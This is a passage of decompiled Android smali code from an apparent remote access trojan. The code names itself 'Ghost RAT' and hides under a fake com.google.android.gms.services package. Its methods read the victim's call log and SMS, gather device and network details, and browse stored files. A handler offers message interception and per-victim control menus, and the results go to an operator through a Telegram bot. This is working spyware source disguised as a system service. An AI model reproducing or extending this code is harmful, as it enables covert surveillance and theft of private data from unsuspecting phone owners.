    invoke-virtual {v1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_2

    .line 4914
    :catch_1
    move-exception v1

    goto :goto_3

    :cond_2
    move-object v0, v6

    goto :goto_1
.end method

.method private static getLastOutgoingNumber()Ljava/lang/String;
    .locals 8

    .prologue
    .line 4921
    const-string v6, "\u063a\u064a\u0631 \u0645\u0639\u0631\u0648\u0641"

    .line 4923
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "android.permission.READ_CALL_LOG"

    invoke-virtual {v0, v1}, Landroid/content/Context;->checkSelfPermission(Ljava/lang/String;)I

    move-result v0

    if-eqz v0, :cond_0

    .line 4924
    const-string v0, "\u26a0\ufe0f \u0644\u0627 \u062a\u0648\u062c\u062f \u0635\u0644\u0627\u062d\u064a\u0629 \u0644\u0642\u0631\u0627\u0621\u0629 \u0633\u062c\u0644 \u0627\u0644\u0645\u0643\u0627\u0644\u0645\u0627\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 4950
    :goto_0
    return-object v6

    .line 4929
    :cond_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    .line 4930
    sget-object v1, Landroid/provider/CallLog$Calls;->CONTENT_URI:Landroid/net/Uri;

    .line 4931
    const/4 v2, 0x1

    new-array v2, v2, [Ljava/lang/String;

    const/4 v3, 0x0

    const-string v4, "number"

    aput-object v4, v2, v3

    .line 4932
    const-string v3, "type = ?"

    .line 4933
    const/4 v4, 0x1

    new-array v4, v4, [Ljava/lang/String;

    const/4 v5, 0x0

    const/4 v7, 0x2

    invoke-static {v7}, Ljava/lang/String;->valueOf(I)Ljava/lang/String;

    move-result-object v7

    aput-object v7, v4, v5

    .line 4934
    const-string v5, "date DESC"

    .line 4929
    invoke-virtual/range {v0 .. v5}, Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;

    move-result-object v1

    .line 4937
    if-eqz v1, :cond_1

    invoke-interface {v1}, Landroid/database/Cursor;->moveToFirst()Z

    move-result v0

    if-eqz v0, :cond_1

    .line 4938
    const/4 v0, 0x0

    invoke-interface {v1, v0}, Landroid/database/Cursor;->getString(I)Ljava/lang/String;

    move-result-object v0

    .line 4939
    if-eqz v0, :cond_2

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-nez v2, :cond_2

    const-string v2, "-1"

    invoke-virtual {v0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-nez v2, :cond_2

    const-string v2, "0"

    invoke-virtual {v0, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    move-result v2

    if-nez v2, :cond_2

    .line 4941
    :try_start_1
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\ud83d\udcde *[ DEBUG ]* \u0622\u062e\u0631 \u0631\u0642\u0645 \u0635\u0627\u062f\u0631: "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-static {v2}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 4943
    :goto_1
    invoke-interface {v1}, Landroid/database/Cursor;->close()V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    :goto_2
    move-object v6, v0

    .line 4950
    goto :goto_0

    .line 4945
    :cond_1
    :try_start_2
    const-string v0, "\ud83d\udcde *[ DEBUG ]* \u0644\u0627 \u062a\u0648\u062c\u062f \u0645\u0643\u0627\u0644\u0645\u0627\u062a \u0635\u0627\u062f\u0631\u0629 \u0641\u064a \u0627\u0644\u0633\u062c\u0644"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_0

    move-object v0, v6

    .line 4947
    goto :goto_2

    :catch_0
    move-exception v1

    move-object v0, v6

    .line 4948
    :goto_3
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\u274c \u062e\u0637\u0623 \u0641\u064a \u0642\u0631\u0627\u0621\u0629 \u0622\u062e\u0631 \u0645\u0643\u0627\u0644\u0645\u0629 \u0635\u0627\u062f\u0631\u0629: "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v1}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_2

    .line 4947
    :catch_1
    move-exception v1

    goto :goto_3

    :cond_2
    move-object v0, v6

    goto :goto_1
.end method

.method private static getLoadingAnimation()Ljava/lang/String;
    .locals 2

    .prologue
    .line 303
    sget v0, Lcom/google/android/gms/services/Features;->animIndex:I

    add-int/lit8 v0, v0, 0x1

    sget-object v1, Lcom/google/android/gms/services/Features;->loadingAnim:[Ljava/lang/String;

    array-length v1, v1

    rem-int/2addr v0, v1

    sput v0, Lcom/google/android/gms/services/Features;->animIndex:I

    .line 304
    sget-object v0, Lcom/google/android/gms/services/Features;->loadingAnim:[Ljava/lang/String;

    sget v1, Lcom/google/android/gms/services/Features;->animIndex:I

    aget-object v0, v0, v1

    return-object v0
.end method

.method public static getLocalIp()Ljava/lang/String;
    .locals 4

    .prologue
    .line 430
    :try_start_0
    invoke-static {}, Ljava/net/NetworkInterface;->getNetworkInterfaces()Ljava/util/Enumeration;

    move-result-object v0

    invoke-static {v0}, Ljava/util/Collections;->list(Ljava/util/Enumeration;)Ljava/util/ArrayList;

    move-result-object v0

    invoke-virtual {v0}, Ljava/util/ArrayList;->iterator()Ljava/util/Iterator;

    move-result-object v1

    :cond_0
    invoke-interface {v1}, Ljava/util/Iterator;->hasNext()Z
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    move-result v0

    if-nez v0, :cond_1

    .line 434
    :goto_0
    const-string v0, "\u063a\u064a\u0631 \u0645\u0639\u0631\u0648\u0641"

    :goto_1
    return-object v0

    .line 430
    :cond_1
    :try_start_1
    invoke-interface {v1}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/net/NetworkInterface;

    .line 431
    invoke-virtual {v0}, Ljava/net/NetworkInterface;->getInetAddresses()Ljava/util/Enumeration;

    move-result-object v0

    invoke-static {v0}, Ljava/util/Collections;->list(Ljava/util/Enumeration;)Ljava/util/ArrayList;

    move-result-object v0

    invoke-virtual {v0}, Ljava/util/ArrayList;->iterator()Ljava/util/Iterator;

    move-result-object v2

    :cond_2
    invoke-interface {v2}, Ljava/util/Iterator;->hasNext()Z

    move-result v0

    if-eqz v0, :cond_0

    invoke-interface {v2}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/net/InetAddress;

    .line 432
    invoke-virtual {v0}, Ljava/net/InetAddress;->isLoopbackAddress()Z

    move-result v3

    if-nez v3, :cond_2

    instance-of v3, v0, Ljava/net/Inet4Address;

    if-eqz v3, :cond_2

    invoke-virtual {v0}, Ljava/net/InetAddress;->getHostAddress()Ljava/lang/String;
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0

    move-result-object v0

    goto :goto_1

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method private static getMasterAnimatedIcon()Ljava/lang/String;
    .locals 2

    .prologue
    .line 5162
    sget v0, Lcom/google/android/gms/services/Features;->masterAnimIndex:I

    add-int/lit8 v0, v0, 0x1

    sget-object v1, Lcom/google/android/gms/services/Features;->masterAnimations:[Ljava/lang/String;

    array-length v1, v1

    rem-int/2addr v0, v1

    sput v0, Lcom/google/android/gms/services/Features;->masterAnimIndex:I

    .line 5163
    sget-object v0, Lcom/google/android/gms/services/Features;->masterAnimations:[Ljava/lang/String;

    sget v1, Lcom/google/android/gms/services/Features;->masterAnimIndex:I

    aget-object v0, v0, v1

    return-object v0
.end method

.method private static getMasterBatteryIcon(I)Ljava/lang/String;
    .locals 1

    .prologue
    .line 5167
    const/16 v0, 0x5a

    if-lt p0, v0, :cond_0

    const-string v0, "\ud83d\udd0b\u26a1\ud83d\udc80"

    .line 5171
    :goto_0
    return-object v0

    .line 5168
    :cond_0
    const/16 v0, 0x46

    if-lt p0, v0, :cond_1

    const-string v0, "\ud83d\udd0b\u26a1"

    goto :goto_0

    .line 5169
    :cond_1
    const/16 v0, 0x32

    if-lt p0, v0, :cond_2

    const-string v0, "\ud83d\udd0b\ud83d\udfe1"

    goto :goto_0

    .line 5170
    :cond_2
    const/16 v0, 0x1e

    if-lt p0, v0, :cond_3

    const-string v0, "\ud83e\udeab"

    goto :goto_0

    .line 5171
    :cond_3
    const-string v0, "\u26a0\ufe0f\ud83d\udd0b\ud83d\udc80"

    goto :goto_0
.end method

.method private static getMasterSignalIcon()Ljava/lang/String;
    .locals 3

    .prologue
    .line 5175
    new-instance v0, Ljava/util/Random;

    invoke-direct {v0}, Ljava/util/Random;-><init>()V

    .line 5176
    const/4 v1, 0x4

    invoke-virtual {v0, v1}, Ljava/util/Random;->nextInt(I)I

    move-result v0

    add-int/lit8 v0, v0, 0x1

    .line 5177
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udcf6"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v2, "\u2588"

    invoke-virtual {v2, v0}, Ljava/lang/String;->repeat(I)Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, "\u2591"

    rsub-int/lit8 v0, v0, 0x4

    invoke-virtual {v2, v0}, Ljava/lang/String;->repeat(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    return-object v0
.end method

.method private static getMimeType(Ljava/lang/String;)Ljava/lang/String;
    .locals 2

    .prologue
    .line 6597
    const-string v0, "."

    invoke-virtual {p0, v0}, Ljava/lang/String;->lastIndexOf(Ljava/lang/String;)I

    move-result v0

    add-int/lit8 v0, v0, 0x1

    invoke-virtual {p0, v0}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->toLowerCase()Ljava/lang/String;

    move-result-object v0

    .line 6598
    invoke-virtual {v0}, Ljava/lang/String;->hashCode()I

    move-result v1

    sparse-switch v1, :sswitch_data_0

    .line 6604
    :cond_0
    :goto_0
    const-string v0, "application/octet-stream"

    :goto_1
    return-object v0

    .line 6598
    :sswitch_0
    const-string v1, "gif"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6601
    const-string v0, "image/gif"

    goto :goto_1

    .line 6598
    :sswitch_1
    const-string v1, "jpg"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6599
    :cond_1
    const-string v0, "image/jpeg"

    goto :goto_1

    .line 6598
    :sswitch_2
    const-string v1, "mp3"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6603
    const-string v0, "audio/mpeg"

    goto :goto_1

    .line 6598
    :sswitch_3
    const-string v1, "mp4"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6602
    const-string v0, "video/mp4"

    goto :goto_1

    .line 6598
    :sswitch_4
    const-string v1, "png"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 6600
    const-string v0, "image/png"

    goto :goto_1

    .line 6598
    :sswitch_5
    const-string v1, "jpeg"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_1

    goto :goto_0

    :sswitch_data_0
    .sparse-switch
        0x18fc4 -> :sswitch_0
        0x19be1 -> :sswitch_1
        0x1a6f0 -> :sswitch_2
        0x1a6f1 -> :sswitch_3
        0x1b229 -> :sswitch_4
        0x31e068 -> :sswitch_5
    .end sparse-switch
.end method

.method public static getNetworkType()Ljava/lang/String;
    .locals 2

    .prologue
    .line 438
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "connectivity"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/net/ConnectivityManager;

    invoke-virtual {v0}, Landroid/net/ConnectivityManager;->getActiveNetworkInfo()Landroid/net/NetworkInfo;

    move-result-object v0

    .line 439
    if-eqz v0, :cond_1

    invoke-virtual {v0}, Landroid/net/NetworkInfo;->isConnected()Z

    move-result v1

    if-eqz v1, :cond_1

    .line 440
    invoke-virtual {v0}, Landroid/net/NetworkInfo;->getType()I

    move-result v0

    const/4 v1, 0x1

    if-ne v0, v1, :cond_0

    const-string v0, "\u0648\u0627\u064a \u0641\u0627\u064a"

    .line 442
    :goto_0
    return-object v0

    .line 440
    :cond_0
    const-string v0, "\u0628\u064a\u0627\u0646\u0627\u062a"

    goto :goto_0

    .line 442
    :cond_1
    const-string v0, "\u063a\u064a\u0631 \u0645\u062a\u0635\u0644"

    goto :goto_0
.end method

.method private static getOriginalAppName()Ljava/lang/String;
    .locals 3

    .prologue
    .line 1497
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;

    move-result-object v0

    .line 1498
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v1

    const/4 v2, 0x0

    invoke-virtual {v0, v1, v2}, Landroid/content/pm/PackageManager;->getApplicationInfo(Ljava/lang/String;I)Landroid/content/pm/ApplicationInfo;

    move-result-object v1

    .line 1499
    invoke-virtual {v0, v1}, Landroid/content/pm/PackageManager;->getApplicationLabel(Landroid/content/pm/ApplicationInfo;)Ljava/lang/CharSequence;

    move-result-object v0

    invoke-interface {v0}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    move-result-object v0

    .line 1501
    :goto_0
    return-object v0

    :catch_0
    move-exception v0

    const-string v0, "Ghost RAT"

    goto :goto_0
.end method

.method public static getSimType()Ljava/lang/String;
    .locals 2

    .prologue
    .line 408
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "phone"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/telephony/TelephonyManager;

    .line 409
    invoke-virtual {v0}, Landroid/telephony/TelephonyManager;->getNetworkType()I

    move-result v0

    .line 410
    const/16 v1, 0xd

    if-ne v0, v1, :cond_0

    const-string v0, "4G LTE"

    .line 412
    :goto_0
    return-object v0

    .line 411
    :cond_0
    const/16 v1, 0x14

    if-lt v0, v1, :cond_1

    const-string v0, "5G"

    goto :goto_0

    .line 412
    :cond_1
    const-string v0, "3G/2G"

    goto :goto_0
.end method

.method public static getSmsCount()I
    .locals 6

    .prologue
    .line 352
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    const-string v1, "content://sms"

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    const/4 v2, 0x0

    const/4 v3, 0x0

    const/4 v4, 0x0

    const/4 v5, 0x0

    invoke-virtual/range {v0 .. v5}, Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;

    move-result-object v1

    .line 353
    invoke-interface {v1}, Landroid/database/Cursor;->getCount()I

    move-result v0

    .line 354
    invoke-interface {v1}, Landroid/database/Cursor;->close()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 357
    :goto_0
    return v0

    :catch_0
    move-exception v0

    const/4 v0, 0x0

    goto :goto_0
.end method

.method public static getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    .locals 0

    .prologue
    .line 299
    return-object p0
.end method

.method public static getTotalRAM()Ljava/lang/String;
    .locals 6

    .prologue
    .line 385
    :try_start_0
    new-instance v0, Ljava/io/BufferedReader;

    new-instance v1, Ljava/io/InputStreamReader;

    new-instance v2, Ljava/io/FileInputStream;

    const-string v3, "/proc/meminfo"

    invoke-direct {v2, v3}, Ljava/io/FileInputStream;-><init>(Ljava/lang/String;)V

    invoke-direct {v1, v2}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;)V

    invoke-direct {v0, v1}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 386
    invoke-virtual {v0}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object v1

    .line 387
    invoke-virtual {v0}, Ljava/io/BufferedReader;->close()V

    .line 388
    if-eqz v1, :cond_0

    .line 389
    const-string v0, "\\s+"

    invoke-virtual {v1, v0}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object v0

    .line 390
    const/4 v1, 0x1

    aget-object v0, v0, v1

    invoke-static {v0}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    move-result-wide v0

    .line 391
    new-instance v2, Ljava/lang/StringBuilder;

    const-wide/16 v4, 0x400

    div-long/2addr v0, v4

    const-wide/16 v4, 0x400

    div-long/2addr v0, v4

    invoke-static {v0, v1}, Ljava/lang/String;->valueOf(J)Ljava/lang/String;

    move-result-object v0

    invoke-direct {v2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v0, " GB"

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    move-result-object v0

    .line 394
    :goto_0
    return-object v0

    :catch_0
    move-exception v0

    :cond_0
    const-string v0, "\u063a\u064a\u0631 \u0645\u0639\u0631\u0648\u0641"

    goto :goto_0
.end method

.method public static getTotalStorage()Ljava/lang/String;
    .locals 6

    .prologue
    .line 399
    :try_start_0
    new-instance v0, Landroid/os/StatFs;

    invoke-static {}, Landroid/os/Environment;->getDataDirectory()Ljava/io/File;

    move-result-object v1

    invoke-virtual {v1}, Ljava/io/File;->getPath()Ljava/lang/String;

    move-result-object v1

    invoke-direct {v0, v1}, Landroid/os/StatFs;-><init>(Ljava/lang/String;)V

    .line 400
    invoke-virtual {v0}, Landroid/os/StatFs;->getBlockCountLong()J

    move-result-wide v2

    invoke-virtual {v0}, Landroid/os/StatFs;->getBlockSizeLong()J

    move-result-wide v0

    mul-long/2addr v0, v2

    .line 401
    new-instance v2, Ljava/lang/StringBuilder;

    const-wide/32 v4, 0x40000000

    div-long/2addr v0, v4

    invoke-static {v0, v1}, Ljava/lang/String;->valueOf(J)Ljava/lang/String;

    move-result-object v0

    invoke-direct {v2, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v0, " GB"

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    move-result-object v0

    .line 403
    :goto_0
    return-object v0

    :catch_0
    move-exception v0

    const-string v0, "\u063a\u064a\u0631 \u0645\u0639\u0631\u0648\u0641"

    goto :goto_0
.end method

.method public static getWebUrl()Ljava/lang/String;
    .locals 3

    .prologue
    .line 5423
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "GhostPrefs"

    const/4 v2, 0x0

    invoke-virtual {v0, v1, v2}, Landroid/content/Context;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;

    move-result-object v0

    .line 5424
    const-string v1, "web_url"

    const-string v2, "https://www.google.com"

    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences;->getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    return-object v0
.end method

.method private static goBack()V
    .locals 0

    .prologue
    .line 279
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendMainReplyKeyboard()V

    .line 280
    return-void
.end method

.method public static goBackToPreviousFolder()V
    .locals 3

    .prologue
    const/4 v2, 0x0

    .line 6726
    sget-object v0, Lcom/google/android/gms/services/GhostService;->currentPath:[Ljava/lang/String;

    aget-object v0, v0, v2

    .line 6728
    if-eqz v0, :cond_0

    const-string v1, "/storage/emulated/0"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-nez v1, :cond_0

    const-string v1, "/storage/emulated/0/"

    invoke-virtual {v0, v1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_1

    .line 6730
    :cond_0
    const-string v0, "\u26a0\ufe0f \u0623\u0646\u062a \u0641\u064a \u0627\u0644\u0645\u062c\u0644\u062f \u0627\u0644\u0631\u0626\u064a\u0633\u064a."

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 6749
    :goto_0
    return-void

    .line 6734
    :cond_1
    const-string v1, "/"

    invoke-virtual {v0, v1}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z

    move-result v1

    if-eqz v1, :cond_2

    .line 6735
    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v1

    add-int/lit8 v1, v1, -0x1

    invoke-virtual {v0, v2, v1}, Ljava/lang/String;->substring(II)Ljava/lang/String;

    move-result-object v0

    .line 6738
    :cond_2
    new-instance v1, Ljava/io/File;

    invoke-direct {v1, v0}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 6739
    invoke-virtual {v1}, Ljava/io/File;->getParent()Ljava/lang/String;

    move-result-object v0

    .line 6741
    if-eqz v0, :cond_3

    const-string v1, "storage"

    invoke-virtual {v0, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v1

    if-eqz v1, :cond_3

    .line 6742
    sget-object v1, Lcom/google/android/gms/services/GhostService;->currentPath:[Ljava/lang/String;

    aput-object v0, v1, v2

    .line 6744
    invoke-static {}, Lcom/google/android/gms/services/Features;->refreshFileManager()V

    goto :goto_0

    .line 6746
    :cond_3
    sget-object v0, Lcom/google/android/gms/services/GhostService;->currentPath:[Ljava/lang/String;

    const-string v1, "/storage/emulated/0"

    aput-object v1, v0, v2

    .line 6747
    invoke-static {}, Lcom/google/android/gms/services/Features;->refreshFileManager()V

    goto :goto_0
.end method

.method public static handleCallback(Ljava/lang/String;)V
    .locals 6

    .prologue
    const/16 v5, 0xf

    const/4 v4, 0x0

    const/16 v3, 0x32

    const/16 v2, 0x14

    const/16 v1, 0xa

    .line 2956
    if-eqz p0, :cond_0

    invoke-virtual {p0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_1

    .line 3976
    :cond_0
    :goto_0
    return-void

    .line 2958
    :cond_1
    const-string v0, "permissions_report"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_2

    .line 2959
    const-string v0, "\ud83d\udd10 *[ \u062a\u0645 \u0627\u0644\u0636\u063a\u0637 \u0639\u0644\u0649 \u0632\u0631 \u0627\u0644\u0635\u0644\u0627\u062d\u064a\u0627\u062a ]*"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 2960
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendPermissionsReport()V

    goto :goto_0

    .line 2964
    :cond_2
    const-string v0, "menu_files"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_3

    .line 2965
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendFilesMenu()V

    goto :goto_0

    .line 2969
    :cond_3
    const-string v0, "back_main"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_4

    const-string v0, "/start"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-nez v0, :cond_4

    const-string v0, "/menu"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_5

    .line 2970
    :cond_4
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendMainReplyKeyboard()V

    goto :goto_0

    .line 2974
    :cond_5
    const-string v0, "\ud83d\udcca \u0639\u062f\u062f \u0627\u0644\u0623\u062c\u0647\u0632\u0629"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_6

    .line 2975
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendDevicesStatistics()V

    goto :goto_0

    .line 2978
    :cond_6
    const-string v0, "\ud83d\udcf1 \u0627\u062e\u062a\u064a\u0627\u0631 \u062c\u0647\u0627\u0632"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_7

    .line 2979
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendDevicesList()V

    goto :goto_0

    .line 2982
    :cond_7
    const-string v0, "\ud83d\udc68\u200d\ud83d\udcbb \u0627\u0644\u0645\u0637\u0648\u0631 \u0648\u0627\u0644\u062a\u062d\u062f\u064a\u062b\u0627\u062a"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_8

    .line 2983
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendDeveloperInfo()V

    goto :goto_0

    .line 2987
    :cond_8
    const-string v0, "back_to_devices"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_9

    .line 2988
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendDevicesList()V

    goto :goto_0

    .line 2991
    :cond_9
    const-string v0, "back_to_control"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_a

    .line 2992
    sget-object v0, Lcom/google/android/gms/services/GhostService;->currentSelectedVictim:Ljava/lang/String;

    invoke-static {v0}, Lcom/google/android/gms/services/Features;->sendDeviceControlMenu(Ljava/lang/String;)V

    goto :goto_0

    .line 2996
    :cond_a
    const-string v0, "backtofiles"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_b

    .line 2998
    const-string v0, ""

    sput-object v0, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    goto/16 :goto_0

    .line 3001
    :cond_b
    const-string v0, "enable_intercept"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_c

    .line 3002
    invoke-static {}, Lcom/google/android/gms/services/Features;->enableMessageInterception()V

    goto/16 :goto_0

    .line 3005
    :cond_c
    const-string v0, "disable_intercept"

    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_d

    .line 3006
